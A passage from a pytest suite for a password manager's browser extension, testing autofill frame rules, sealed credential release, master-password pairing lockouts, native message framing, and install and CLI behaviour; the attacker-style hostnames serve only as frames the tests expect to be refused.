    channel, extension = attach(broker, {5: [Document('TOP', AMAZON_TOP), Document('APX', AMAZON_FRAME, 'TOP')]})
    for field, options in (('cc-number', {}), ('cc-exp', {'format': 'MM/YY'}), ('cc-csc', {}), ('cc-name', {})):
        handle = broker.dispatch(dict(action='search-cards', card_protocol=1))['entries'][0]['handle']
        # The name on card says autocomplete="name": the agent names its purpose.
        pin = amazon_pin(broker, channel, 'APX', field, **({'field_purpose': 'cc-name'} if field == 'cc-name' else {}))
        assert pin == dict(ok=True, target=pin['target'], expires_in=30, field=field, card_delivery=route.DELIVERY)
        receipt = broker.dispatch(dict(action='fill-card', card_protocol=1, handle=handle, target=pin['target'],
                                       field=field, **options))
        assert receipt == dict(ok=True, filled=field, card_delivery=route.DELIVERY)
    assert [v for f in extension.filled for v in f.values()] == [CARD['number'], '09/31', CARD['csc'], CARD['name']]
    chain = [dict(document_id='TOP', url=AMAZON_TOP), dict(document_id='APX', url=AMAZON_FRAME)]
    assert popup(broker, channel, 'match', kind='card', **facts('APX', top=AMAZON_TOP, chain=chain, tab=5))['ok'] is True


@pytest.mark.parametrize('case,fills', [('nested', True), ('top-frame', True), ('merchant-frame', True),
                                        ('other-storefront', False), ('foreign-host', False),
                                        ('under-other-storefront', False)])
def test_amazon_frames_follow_the_same_site_rule(case, fills):
    broker = make_broker([CardEntry()])
    tabs = {5: [Document('TOP', AMAZON_TOP), Document('APX', AMAZON_FRAME, 'TOP'),
                Document('SAME', 'https://www.amazon.co.uk/wrap', 'TOP'), Document('DEEP', AMAZON_FRAME, 'SAME'),
                Document('COM', AMAZON_FRAME.replace('amazon.co.uk', 'amazon.com'), 'TOP'),
                Document('WRAPCOM', 'https://www.amazon.com/wrap', 'TOP'), Document('UNDER', AMAZON_FRAME, 'WRAPCOM'),
                Document('EVIL', AMAZON_FRAME.replace('amazon.co.uk', 'amazon.co.uk.evil.test'), 'TOP')]}
    channel, extension = attach(broker, tabs)
    document = {'nested': 'DEEP', 'top-frame': 'TOP', 'merchant-frame': 'SAME', 'other-storefront': 'COM',
                'foreign-host': 'EVIL', 'under-other-storefront': 'UNDER'}[case]
    if fills:
        assert amazon_pin(broker, channel, document)['ok']
    else:
        reason = 'frame-cross-site' if case == 'under-other-storefront' else 'frame-not-processor'
        assert amazon_pin(broker, channel, document) == refusal(reason, 'card fill')
        assert not broker.extension.pins and not extension.pins


def test_identity_goes_only_to_frames_of_the_top_origin():
    broker = make_broker([IdentityEntry(title='Home')])
    tabs = {5: [Document('TOP', TOP), Document('FOREIGN', 'https://maps.example.net/', 'TOP')]}
    channel, extension = attach(broker, tabs)

    def pin(document):
        return broker.dispatch(dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                                    frame_id=document, top_url=TOP, selector='#given', field='given-name',
                                    route='extension'))
    assert pin('FOREIGN') == refusal('frame-cross-site', 'identity fill')
    target = pin('TOP')
    assert target['identity_delivery'] == route.DELIVERY
    handle = broker.dispatch(dict(action='search-identities', identity_protocol=1, query='Home'))['entries'][0]['handle']
    receipt = broker.dispatch(dict(action='fill-identity', identity_protocol=1, handle=handle, target=target['target'],
                                   field='given-name', start_deadline=broker.clock() + 4))
    assert receipt == dict(ok=True, filled='given-name', identity_delivery=route.DELIVERY)
    assert extension.filled == [dict(value='Synthetic')]


# ----- user-click popup route ------------------------------------------------
def popup(broker, channel, op, **payload):
    result = broker.extension.popup(channel, dict(type='request', id='p1', op=op, **payload))
    if op == 'match' and result.get('ok'):
        # The match list is sealed with the facts it answers, like values.
        assert set(result) == {'ok', 'sealed'}
        opened = unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, result['sealed'], 'match')
        assert opened['facts'] == {k: payload[k] for k in ('tab_id', 'document_id', 'chain', 'kind')}
        return dict(ok=True, kind=payload['kind'], entries=opened['values']['entries'])
    return result


def facts(document='TOP', top=LOGIN, chain=None, tab=3):
    return dict(tab_id=tab, document_id=document, top_url=top, chain=chain or [dict(document_id='TOP', url=top)])


def test_popup_excludes_descendants_of_the_recycle_bin():
    from types import SimpleNamespace
    broker = make_broker()
    channel, _ = attach(broker, {})
    [entry] = broker.vault.entries
    recycled = SimpleNamespace(uuid='bin', is_root_group=False)
    broker.vault.recyclebin_group = recycled
    entry.group = SimpleNamespace(uuid='nested', parentgroup=recycled)
    assert popup(broker, channel, 'match', kind='login', **facts())['entries'] == []


def test_popup_refuses_access_while_save_outcome_is_uncertain():
    from types import SimpleNamespace
    broker = make_broker()
    channel, _ = attach(broker, {})
    [row] = popup(broker, channel, 'match', kind='login', **facts())['entries']
    broker.vault._akdbx_store = SimpleNamespace(recovery_required=True)
    assert not popup(broker, channel, 'match', kind='login', **facts())['ok']
    assert not popup(broker, channel, 'release', handle=row['handle'], roles=['password'], formats={}, **facts())['ok']
    assert popup(broker, channel, 'state')['ok']


def test_popup_match_returns_metadata_only_and_release_is_bound_to_the_document():
    broker = make_broker([Entry(username=USERNAME, password=PASSWORD, url=LOGIN),
                          Entry(username='other', password='x', url='https://other.example.org/')])
    channel, _ = attach(broker, {})
    match = popup(broker, channel, 'match', kind='login', **facts())
    assert match['ok'] and [set(e) for e in match['entries']] == [{'title', 'username', 'handle'}]
    assert PASSWORD not in json.dumps(match) and match['entries'][0]['username'] == USERNAME
    handle = match['entries'][0]['handle']
    wrong = popup(broker, channel, 'release', handle=handle, roles=['password'], formats={},
                  **facts(chain=[dict(document_id='TOP', url=LOGIN)], document='TOP', tab=4))
    assert wrong['ok'] is False
    # The handle was spent by the refused attempt: match again.
    assert popup(broker, channel, 'release', handle=handle, roles=['password'], formats={}, **facts())['ok'] is False
    handle = popup(broker, channel, 'match', kind='login', **facts())['entries'][0]['handle']
    released = popup(broker, channel, 'release', handle=handle, roles=['username', 'password'], formats={}, **facts())
    assert set(released) == {'ok', 'sealed'} and PASSWORD not in json.dumps(released)
    assert unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'],
                  'release:' + handle) == dict(values=dict(username=USERNAME, password=PASSWORD),
                                               facts=dict(tab_id=3, document_id='TOP', kind='login',
                                                          chain=[dict(document_id='TOP', url=LOGIN)],
                                                          roles=['username', 'password'], formats={}))
    # A ciphertext answers only its own selection: another context fails.
    with pytest.raises(Exception):
        unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'], 'release:other')
    # A process without the extension's private key cannot read it.
    stranger, stranger_public = new_key()
    with pytest.raises(Exception):
        unseal(stranger, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'], 'release:' + handle)


def test_popup_refuses_cross_site_login_frames_and_foreign_card_frames():
    broker = make_broker([Entry(username=USERNAME, password=PASSWORD, url='https://evil.example.net/'), CardEntry()])
    channel, _ = attach(broker, {})
    chain = [dict(document_id='TOP', url=LOGIN), dict(document_id='EVIL', url='https://evil.example.net/login')]
    assert popup(broker, channel, 'match', kind='login', **facts('EVIL', chain=chain))['ok'] is False
    chain = [dict(document_id='TOP', url=TOP), dict(document_id='F', url='https://pay.attacker.example/')]
    assert popup(broker, channel, 'match', kind='card', **facts('F', top=TOP, chain=chain))['ok'] is False
    chain = [dict(document_id='TOP', url=TOP), dict(document_id='S', url=STRIPE)]
    match = popup(broker, channel, 'match', kind='card', **facts('S', top=TOP, chain=chain))
    assert match['ok'] and set(match['entries'][0]) == {'title', 'brand', 'last_four', 'handle'}
    assert CARD['number'] not in json.dumps(match)
    handle = match['entries'][0]['handle']
    released = popup(broker, channel, 'release', handle=handle, roles=['cc-number', 'cc-exp'],
                     formats={'cc-exp': 'MM/YY'}, **facts('S', top=TOP, chain=chain))
    assert CARD['number'] not in json.dumps(released)
    assert unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'],
                  'release:' + handle)['values'] == {'cc-number': CARD['number'], 'cc-exp': '09/31'}


@pytest.mark.parametrize('case', ['card-element', 'habanero', 'site', 'nested', 'top-level'])
def test_popup_matches_cards_in_every_frame_the_rule_accepts(case):
    broker = make_broker([CardEntry()])
    channel, _ = attach(broker, {})
    top = STRIPE_CARD_ELEMENT if case == 'top-level' else TOP
    chain = {
        'card-element': [dict(document_id='TOP', url=TOP), dict(document_id='C', url=STRIPE_CARD_ELEMENT)],
        'habanero': [dict(document_id='TOP', url=TOP), dict(document_id='C', url=HABANERO)],
        'site': [dict(document_id='TOP', url=TOP), dict(document_id='C', url='https://pay.example.com/card')],
        'nested': [dict(document_id='TOP', url=TOP), dict(document_id='SAME', url='https://shop.example.com/pay'),
                   dict(document_id='C', url=STRIPE_CARD_ELEMENT)],
        'top-level': [dict(document_id='C', url=STRIPE_CARD_ELEMENT)],
    }[case]
    match = popup(broker, channel, 'match', kind='card', **facts('C', top=top, chain=chain))
    assert match['ok'] and CARD['number'] not in json.dumps(match)
    handle = match['entries'][0]['handle']
    released = popup(broker, channel, 'release', handle=handle, roles=['cc-number', 'cc-exp', 'cc-csc'],
                     formats={'cc-exp': 'MM/YY'}, **facts('C', top=top, chain=chain))
    assert unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'],
                  'release:' + handle)['values'] == {'cc-number': CARD['number'], 'cc-exp': '09/31', 'cc-csc': CARD['csc']}


@pytest.mark.parametrize('case', ['foreign', 'lookalike', 'under-foreign-parent', 'insecure-top', 'deep'])
def test_popup_refuses_card_frames_outside_the_rule(case):
    broker = make_broker([CardEntry()])
    channel, _ = attach(broker, {})
    top = 'http://shop.example.com/checkout' if case == 'insecure-top' else TOP
    chain = {
        'foreign': [dict(document_id='TOP', url=TOP), dict(document_id='C', url='https://pay.attacker.example/')],
        'lookalike': [dict(document_id='TOP', url=TOP),
                      dict(document_id='C', url=HABANERO.replace('js.stripe.com', 'js.stripe.com.evil.test'))],
        'under-foreign-parent': [dict(document_id='TOP', url=TOP), dict(document_id='W', url='https://ads.example.net/'),
                                 dict(document_id='C', url=HABANERO)],
        'insecure-top': [dict(document_id='TOP', url=top), dict(document_id='C', url=HABANERO)],
        'deep': [dict(document_id='TOP', url=TOP)] + [dict(document_id=f'S{i}', url=TOP) for i in range(16)]
                + [dict(document_id='C', url=HABANERO)],
    }[case]
    assert popup(broker, channel, 'match', kind='card', **facts('C', top=top, chain=chain))['ok'] is False
    assert not broker.extension.selections


def test_popup_release_checks_the_rule_again():
    broker = make_broker([CardEntry()])
    channel, _ = attach(broker, {})
    chain = [dict(document_id='TOP', url=TOP), dict(document_id='C', url='https://pay.attacker.example/')]
    entry = next(iter(broker.vault.entries))
    # Even a selection for that document (none is issued) releases nothing.
    broker.extension.selections['h' * 64] = route.Selection(entry, channel.id, 3, 'C', 'card', chain,
                                                            broker.extension.clock() + 60)
    released = popup(broker, channel, 'release', handle='h' * 64, roles=['cc-number', 'cc-exp', 'cc-csc'],
                     formats={'cc-exp': 'MM/YY'}, **facts('C', top=TOP, chain=chain))
    assert released['ok'] is False and CARD['number'] not in json.dumps(released)


def test_popup_on_locked_broker_reports_locked_and_releases_nothing():
    broker = make_broker(locked=True)
    broker.unlock_url = 'https://unlock.example.test:9443/?token=synthetic'
    channel, _ = attach(broker, {})
    result = popup(broker, channel, 'match', kind='login', **facts())
    assert result == dict(ok=False, error='vault locked', unlock_url=broker.unlock_url)
    state = popup(broker, channel, 'state')
    assert state['ok'] and state['locked'] is True and state['paired'] is True


def test_popup_skips_expired_cards():
    class Expired(CardEntry):
        def get_custom_property(self, key):
            return {**{CARD_MARKER: 'v1'}, **{f: v for f, v in ((CARD_FIELDS[k], CARD[k]) for k in CARD)},
                    CARD_FIELDS['year']: '2020'}.get(key)
    broker = make_broker([Expired()])
    channel, _ = attach(broker, {})
    assert popup(broker, channel, 'match', kind='card', **facts(top=TOP, chain=[dict(document_id='TOP', url=TOP)]))['entries'] == []


# ----- attach over a real socket -----------------------------------------------
@pytest.fixture
def pair_of_sockets(monkeypatch):
    import select as select_module

    def readable(connection, timeout):
        return bool(select_module.select([connection], [], [], timeout)[0])
    monkeypatch.setattr(route, '_wait_readable', readable)
    left, right = socket.socketpair()
    yield left, right
    left.close()
    right.close()


@pytest.mark.parametrize('request_fields', [
    dict(extension_id='a' * 32), dict(public_key='short'), dict(public_key='A' * 87), dict(extension_protocol=2),
    dict(browser='other'),
    dict(extra=True)])
def test_attach_refuses_other_extensions_keys_and_protocols(pair_of_sockets, request_fields):
    broker_side, host_side = pair_of_sockets
    request = dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                   browser='helium', public_key=KEY)
    request.update(request_fields)
    broker = make_broker()
    broker.extension.attach(broker_side, request)
    assert receive_message(host_side) == dict(type='error', error='extension attach refused')
    assert broker.extension.channels == {}


def test_attach_serves_calls_and_popup_requests_over_one_connection(pair_of_sockets):
    broker_side, host_side = pair_of_sockets
    broker = make_broker()
    request = dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                   browser='edge', public_key=KEY)
    worker = threading.Thread(target=broker.extension.attach, args=(broker_side, request), daemon=True)
    worker.start()
    attached = receive_message(host_side)
    assert attached['type'] == 'attached' and attached['paired'] is False and attached['pairing']['code']
    assert attached['broker_public_key'] and attached['pairing']['code'] == route.pairing_code(
        hashlib.sha256(EXTENSION_PUBLIC).digest())
    broker.extension.approved.append(hashlib.sha256(EXTENSION_PUBLIC).digest())
    channel = broker.extension._paired_channel()[0]
    result = {}
    caller = threading.Thread(target=lambda: result.update(channel.call('frames', 5, top_url=LOGIN, tab_id=None)))
    caller.start()
    call = receive_message(host_side)
    assert call['type'] == 'call' and call['op'] == 'frames'
    send_message(host_side, dict(type='reply', id=call['id'], result=dict(ok=True, tabs=[])))
    caller.join(5)
    assert result == dict(ok=True, tabs=[])
    send_message(host_side, dict(type='request', id='p1', op='state'))
    response = receive_message(host_side)
    assert response['type'] == 'response' and response['result']['paired'] is True
    host_side.close()
    worker.join(5)
    assert broker.extension.channels == {}


# ----- native messaging framing --------------------------------------------------
def frame(value):
    data = json.dumps(value).encode() if not isinstance(value, bytes) else value
    return struct.pack('<I', len(data)) + data


@pytest.mark.parametrize('raw', [struct.pack('<I', 0), struct.pack('<I', MAX_MESSAGE + 1) + b'{}',
                                 struct.pack('<I', 10) + b'{}', b'\x01\x00', frame(b'[1]'), frame(b'\xff\xfe')])
def test_native_frames_refuse_bad_sizes_and_payloads(raw):
    with pytest.raises(extension_host.FrameError):
        extension_host.read_frame(io.BytesIO(raw))


def test_native_frames_round_trip_and_cap_outgoing_size():
    stream = io.BytesIO()
    extension_host.write_frame(stream, dict(type='state', paired=True))
    assert extension_host.read_frame(io.BytesIO(stream.getvalue())) == dict(type='state', paired=True)
    assert extension_host.read_frame(io.BytesIO(b'')) is None
    with pytest.raises(extension_host.FrameError):
        extension_host.write_frame(io.BytesIO(), dict(data='x' * MAX_MESSAGE))


def test_host_refuses_other_callers_and_bad_hello_without_connecting():
    connected = []
    hello = frame(dict(type='hello', protocol=1, public_key=KEY))
    out = io.BytesIO()
    assert extension_host.relay(io.BytesIO(hello), out, 'chrome-extension://' + 'a' * 32 + '/', 'helium',
                                lambda: connected.append(1)) == 1
    for bad in (dict(type='hello', protocol=1, public_key='x'), dict(type='reply', id=1), dict(type='hello', protocol=2,
                                                                                              public_key=KEY)):
        assert extension_host.relay(io.BytesIO(frame(bad)), out, route.EXTENSION_ORIGIN, 'helium',
                                    lambda: connected.append(1)) == 1
    assert connected == [] and out.getvalue() == b''


def test_host_relays_only_known_message_types(pair_of_sockets):
    broker_side, host_side = pair_of_sockets
    messages = frame(dict(type='hello', protocol=1, public_key=KEY)) + frame(dict(type='reply', id=1, result={})) \
        + frame(dict(type='unexpected'))
    out = io.BytesIO()
    status = extension_host.relay(io.BytesIO(messages), out, route.EXTENSION_ORIGIN, 'chrome', lambda: host_side)
    assert status == 0
    attach_request = receive_message(broker_side)
    assert attach_request == dict(action='extension-attach', extension_protocol=1, extension_id=route.EXTENSION_ID,
                                  browser='chrome', public_key=KEY)
    assert receive_message(broker_side) == dict(type='reply', id=1, result={})
    # The unknown type ended the session instead of reaching the broker.
    broker_side.settimeout(1)
    assert broker_side.recv(1) == b''


def test_host_reports_an_unreachable_broker_and_exits():
    out = io.BytesIO()

    def unavailable():
        raise FileNotFoundError()
    hello = frame(dict(type='hello', protocol=1, public_key=KEY))
    assert extension_host.relay(io.BytesIO(hello), out, route.EXTENSION_ORIGIN, 'helium', unavailable) == 0
    assert extension_host.read_frame(io.BytesIO(out.getvalue())) == dict(type='state', connected=False,
                                                                         error='broker unavailable')


# ----- pairing page -----------------------------------------------------------------
class PageHandler:
    def __init__(self, path, command='GET', body=b'', origin='https://unlock.example.test:9443'):
        self.path, self.command = path, command
        self.headers = {'Content-Type': 'application/x-www-form-urlencoded', 'Content-Length': str(len(body)),
                        **({'Origin': origin} if origin else {})}
        self.rfile = io.BytesIO(body)
        self.sent = []

    def _identity(self):
        return 'synthetic user'

    def _token(self):
        from urllib.parse import parse_qs, urlsplit
        return parse_qs(urlsplit(self.path).query).get('token', [''])[0]

    def _expired(self):
        return False

    def _send(self, status, body, **_):
        self.sent.append((int(status), body.decode()))


@pytest.mark.parametrize('locked', [False, True])
def test_pairing_page_needs_the_master_password(locked):
    from akdbx.extension_web import handle_pairing
    from akdbx.web_unlock import UnlockState
    master = 'synthetic master'
    vault = SimpleNamespace(entries=[], password=master)
    broker = make_broker(locked=locked)
    if not locked:
        broker.vault = vault
    channel, _ = attach(broker, {}, paired=False)
    info = broker.extension._pairing_info(channel.digest)
    path = '/extension/pair?token=' + info['url'].split('token=')[1]

    def opener(_database, password, _keyfile):
        if password != master:
            raise CredentialsError('synthetic failure')
        return vault
    state = UnlockState(broker, None, None, opener)
    page = PageHandler(path)
    assert handle_pairing(page, state) and page.sent[0][0] == 200 and info['code'] in page.sent[0][1]
    wrong = PageHandler(path, 'POST', b'password=wrong&confirmed=yes')
    handle_pairing(wrong, state)
    assert wrong.sent[0][0] == 401 and broker.extension.approved == [] and broker.locked is locked
    no_origin = PageHandler(path, 'POST', b'password=synthetic+master&confirmed=yes', origin=None)
    handle_pairing(no_origin, state)
    assert no_origin.sent[0][0] == 400 and broker.extension.approved == []
    right = PageHandler(path, 'POST', b'password=synthetic+master&confirmed=yes')
    handle_pairing(right, state)
    assert right.sent[0][0] == 200 and broker.extension.approved == [channel.digest]
    assert broker.locked is False and master not in right.sent[0][1]
    assert not handle_pairing(PageHandler('/other'), state)


@pytest.mark.parametrize('locked', [False, True])
def test_pairing_failures_share_the_unlock_links_three_attempts(locked):
    from akdbx.extension_web import handle_pairing
    from akdbx.web_unlock import UnlockState
    master = 'synthetic master'
    vault = SimpleNamespace(entries=[], password=master)
    broker = make_broker(locked=locked)
    if not locked:
        broker.vault = vault
    channel, _ = attach(broker, {}, paired=False)
    info = broker.extension._pairing_info(channel.digest)
    path = '/extension/pair?token=' + info['url'].split('token=')[1]
    calls = []

    def opener(_database, password, _keyfile):
        calls.append(password)
        if password != master:
            raise CredentialsError('synthetic failure')
        return vault
    state = UnlockState(broker, None, None, opener, public_base='https://unlock.example.test:9443')
    broker.unlock_link = state
    statuses = []
    for _ in range(3):
        page = PageHandler(path, 'POST', b'password=wrong&confirmed=yes')
        handle_pairing(page, state)
        statuses.append(page.sent[0][0])
    assert statuses == [401, 401, 403] and state.blocked and broker.unlock_blocked
    # The block revoked the pairing link: even the right password fails.
    right = PageHandler(path, 'POST', b'password=synthetic+master&confirmed=yes')
    handle_pairing(right, state)
    assert right.sent[0][0] == 404 and broker.extension.pairings == {}
    assert broker.extension.approved == [] and broker.locked is locked
    assert len(calls) == (3 if locked else 0)
    # A pairing link made while blocked is not offered and cannot try a password.
    assert 'url' not in broker.extension._pairing_info(channel.digest)
    token = next(iter(broker.extension.pairings))
    for page in (PageHandler('/extension/pair?token=' + token),
                 PageHandler('/extension/pair?token=' + token, 'POST', b'password=synthetic+master&confirmed=yes')):
        handle_pairing(page, state)
        assert page.sent[0][0] == 403 and 'new unlock link' in page.sent[0][1]
    assert broker.extension.approved == [] and len(calls) == (3 if locked else 0)


def pairing_setup(*, locked=True, error=None):
    from akdbx.web_unlock import UnlockState
    master = 'synthetic master'
    vault = SimpleNamespace(entries=[], password=master)
    broker = make_broker(locked=locked)
    if not locked:
        broker.vault = vault
    channel, _ = attach(broker, {}, paired=False)
    info = broker.extension._pairing_info(channel.digest)
    path = '/extension/pair?token=' + info['url'].split('token=')[1]
    calls = []

    def opener(_database, password, _keyfile):
        calls.append(password)
        if error is not None:
            raise error
        if password != master:
            raise CredentialsError('synthetic failure')
        return vault
    state = UnlockState(broker, None, None, opener, public_base='https://unlock.example.test:9443')
    broker.unlock_link = state
    return broker, state, path, calls


RIGHT_PAIRING = b'password=synthetic+master&confirmed=yes'


@pytest.mark.parametrize('locked', [False, True])
def test_pairing_link_from_before_a_block_gets_no_new_budget(locked):
    # F3: a pairing link issued before the block must not work with the
    # replacement link's fresh attempts.
    from akdbx.extension_web import handle_pairing
    broker, state, path, calls = pairing_setup(locked=locked)
    for _ in range(3):
        state.record_failure(state.reserve_attempt())  # three failures on the unlock page
    assert state.blocked and broker.extension.pairings == {}
    assert broker.dispatch({'action': 'new-unlock-link', 'user_confirmed': True})['ok'] is True
    page = PageHandler(path, 'POST', RIGHT_PAIRING)
    handle_pairing(page, state)
    assert page.sent[0][0] == 404 and broker.extension.approved == []
    assert broker.locked is locked and calls == [] and state.remaining() == 3


def test_new_unlock_link_revokes_pairing_links_made_while_blocked():
    from akdbx.extension_web import handle_pairing
    broker, state, path, calls = pairing_setup()
    for _ in range(3):
        state.record_failure(state.reserve_attempt())
    channel = next(iter(broker.extension.channels.values()))
    broker.extension._pairing_info(channel.digest)  # a status call while blocked
    token = next(iter(broker.extension.pairings))
    assert broker.dispatch({'action': 'new-unlock-link', 'user_confirmed': True})['ok'] is True
    page = PageHandler('/extension/pair?token=' + token, 'POST', RIGHT_PAIRING)
    handle_pairing(page, state)
    assert page.sent[0][0] == 404 and calls == [] and broker.locked


def test_pairing_rechecks_its_link_just_before_the_password_check():
    # F3: the pairing link is revoked while this attempt waits its turn.
    from akdbx.extension_web import handle_pairing
    broker, state, path, calls = pairing_setup()
    page = PageHandler(path, 'POST', RIGHT_PAIRING)
    state.unlock_lock.acquire()
    worker = threading.Thread(target=handle_pairing, args=(page, state))
    try:
        worker.start()
        deadline = time.monotonic() + 5
        while not state.pending:
            assert time.monotonic() < deadline
            time.sleep(0.005)
        broker.extension.revoke_pairings()
    finally:
        state.unlock_lock.release()
        worker.join(5)
    assert page.sent[0][0] == 404 and calls == [] and broker.locked
    assert state.pending == set() and state.remaining() == 3


@pytest.mark.parametrize('body', [b'password=&confirmed=yes', b'confirmed=yes', b'password=x', b'password',
                                  # H5: parse_qs keeps an invalid escape as text; it must not count.
                                  b'password=wrong%zz&confirmed=yes', b'password=wrong%&confirmed=yes',
                                  b'password=wrong%4&confirmed=yes'])
def test_malformed_pairing_forms_use_no_attempt(body):
    from akdbx.extension_web import handle_pairing
    broker, state, path, calls = pairing_setup()
    for _ in range(4):
        page = PageHandler(path, 'POST', body)
        handle_pairing(page, state)
        assert page.sent[0][0] == 400
    assert calls == [] and state.remaining() == 3 and not state.blocked


def test_pairing_store_errors_do_not_count_as_failed_attempts():
    from akdbx.extension_web import handle_pairing
    broker, state, path, calls = pairing_setup(error=OSError('synthetic disk error'))
    for _ in range(4):
        page = PageHandler(path, 'POST', RIGHT_PAIRING)
        handle_pairing(page, state)
        assert page.sent[0][0] == 503 and 'Could not open the vault.' in page.sent[0][1]
        assert 'synthetic' not in page.sent[0][1]
    assert len(calls) == 4 and state.remaining() == 3 and not state.blocked and broker.locked


# ----- install and build -------------------------------------------------------------
def test_build_fills_the_content_script_from_the_cdp_route(tmp_path):
    from akdbx import browser_card, browser_code, browser_password, card_processor
    built = extension_host.build(tmp_path / 'akdbx-extension')
    manifest = json.loads((built / 'manifest.json').read_text())
    assert manifest['key'] == extension_host.EXTENSION_KEY and manifest['permissions'].count('nativeMessaging') == 1
    content = (built / 'content.js').read_text()
    assert '__' + 'PASSWORD_CAPTURE__' not in content
    for source in (browser_password.CAPTURE, browser_password.FILL, browser_card.PIN_SCRIPT,
                   browser_code.CODE_PIN_SCRIPT, card_processor.GUARD):
        assert source in content
    # The manifest key determines the fixed extension ID.
    import base64
    digest = hashlib.sha256(base64.b64decode(manifest['key'])).hexdigest()[:32]
    assert ''.join(chr(ord('a') + int(c, 16)) for c in digest) == route.EXTENSION_ID
    # Updating the same extension folder is allowed. It removes the settings page that
    # fill extension 0.5.0 to 0.15.x shipped: the manifest no longer names it.
    for name in extension_host.RETIRED_FILES:
        (built / name).write_text('stale')
    extension_host.build(built)
    assert not any((built / name).exists() for name in extension_host.RETIRED_FILES)
    assert 'options_ui' not in manifest and 'optional_host_permissions' not in manifest
    assert manifest['host_permissions'] == ['https://*/*']
    other = tmp_path / 'other'
    other.mkdir()
    (other / 'manifest.json').write_text('{}')
    with pytest.raises(ValueError):
        extension_host.build(other)


def test_launcher_quotes_paths_and_passes_the_browser_origin():
    text = extension_host._launcher_text('helium', '/opt/py thon/bin/python3', None)
    if extension_host.os.name == 'nt':
        assert '-I -m akdbx.extension_host --browser helium' in text and text.endswith('%*\r\n')
        with pytest.raises(ValueError):
            extension_host._launcher_text('chrome', 'C:\\a%PATH%\\python.exe', None)
    else:
        assert text.startswith('#!/bin/sh\nexec ') and "'/opt/py thon/bin/python3'" in text and text.endswith('"$@"\n')


# ----- CLI ------------------------------------------------------------------------------
def run_cli(monkeypatch, capsys, broker, argv):
    from akdbx import cli

    def request(_socket, payload, **_options):
        return json.loads(json.dumps(broker.dispatch(dict(payload))))
    monkeypatch.setattr(cli, 'request', request)
    status = cli.main(['--socket', 'unused', *argv])
    output = capsys.readouterr()
    return status, json.loads(output.out) if output.out.strip() else None, output.err


def test_cli_lists_pins_and_fills_through_the_extension_route(monkeypatch, capsys):
    broker = make_broker()
    channel, extension = attach(broker, {3: [Document('TOP', LOGIN)]})
    status, listing, _ = run_cli(monkeypatch, capsys, broker, ['list-password-frames', '--top-url', LOGIN,
                                                                '--route', 'extension'])
    assert status == 0 and listing['route'] == 'extension'
    status, pin, _ = run_cli(monkeypatch, capsys, broker, [
        'pin-password-target', '--page-id', listing['page_id'], '--frame-id', listing['main_frame_id'],
        '--top-url', LOGIN, '--selector', '#password', '--route', 'extension'])
    assert status == 0 and pin['target_delivery'] == route.DELIVERY
    status, receipt, _ = run_cli(monkeypatch, capsys, broker, ['fill', search(broker), '--mode', 'password',
                                                                '--target', pin['target']])
    assert status == 0 and receipt == dict(ok=True, filled='password', target_delivery=route.DELIVERY)
    assert extension.filled[0]['password'] == PASSWORD



@pytest.mark.parametrize('default_route', route.ROUTES)
def test_cli_pins_cards_on_the_extension_route_without_a_frame_url(monkeypatch, capsys, default_route):
    broker = make_broker([CardEntry()])
    broker.extension.default_route = default_route
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    base = ['pin-card-target', '--page-id', f'{channel.id}.5', '--frame-id', 'TOP', '--top-url', TOP,
            '--selector', '#number', '--field', 'cc-number']
    status, refused, _ = run_cli(monkeypatch, capsys, broker, base + ['--route', 'cdp'])
    assert status == 1 and 'frame-url' in refused['error']  # The cdp route still needs it.
    status, pin, _ = run_cli(monkeypatch, capsys, broker, base + ['--route', 'extension'])
    assert status == 0 and pin['card_delivery'] == route.DELIVERY
    handle = broker.dispatch(dict(action='search-cards', card_protocol=1))['entries'][0]['handle']
    status, receipt, _ = run_cli(monkeypatch, capsys, broker, ['fill-card', handle, '--target', pin['target'],
                                                                '--field', 'cc-number'])
    assert status == 0 and receipt['card_delivery'] == route.DELIVERY


def test_cli_status_validates_pairing_links(monkeypatch, capsys):
    from akdbx import cli
    broker = make_broker()
    attach(broker, {}, paired=False)
    status, result, _ = run_cli(monkeypatch, capsys, broker, ['status'])
    assert status == 0 and result['extension_paired'] is False
    good = dict(ok=True, extension_pairing=[dict(browser='helium', code='ABCD-EFGH',
                                                 url='https://unlock.example.test:9443/extension/pair?token=x')])
    assert cli._validate_response(good, 'https://unlock.example.test:9443') == good
    for bad in ('https://elsewhere.example/extension/pair?token=x', 'https://unlock.example.test:9443/other?token=x'):
        with pytest.raises(Exception):
            cli._validate_response(dict(ok=True, extension_pairing=[dict(browser='helium', code='ABCD-EFGH', url=bad)]),
                                   'https://unlock.example.test:9443')


def test_install_and_uninstall_touch_only_their_own_files(tmp_path, monkeypatch):
    import os
    import uuid
    monkeypatch.setenv('LOCALAPPDATA', str(tmp_path / 'local'))
    monkeypatch.setenv('XDG_DATA_HOME', str(tmp_path / 'data'))
    monkeypatch.setenv('XDG_CONFIG_HOME', str(tmp_path / 'config'))
    monkeypatch.setattr(Path, 'home', lambda: tmp_path)
    monkeypatch.delenv('CHROME_CONFIG_HOME', raising=False)
    test_key = None
    if os.name == 'nt':
        import winreg
        test_key = 'Software\\akdbx-test-' + uuid.uuid4().hex[:8]
        monkeypatch.setitem(extension_host.WINDOWS_KEYS, 'helium', test_key + '\\NativeMessagingHosts')
    try:
        where = extension_host.install('helium')
        manifest = json.loads(open(where['manifest'], encoding='utf-8').read())
        assert manifest == dict(name=route.HOST_NAME, description=manifest['description'], path=where['launcher'],
                                type='stdio', allowed_origins=[route.EXTENSION_ORIGIN])
        if os.name == 'nt':
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, test_key + '\\NativeMessagingHosts\\' + route.HOST_NAME) as h:
                assert winreg.QueryValueEx(h, '')[0] == where['manifest']
        else:
            parent = (tmp_path / 'Library/Application Support/net.imput.helium' if sys.platform == 'darwin'
                      else tmp_path / 'config/net.imput.helium')
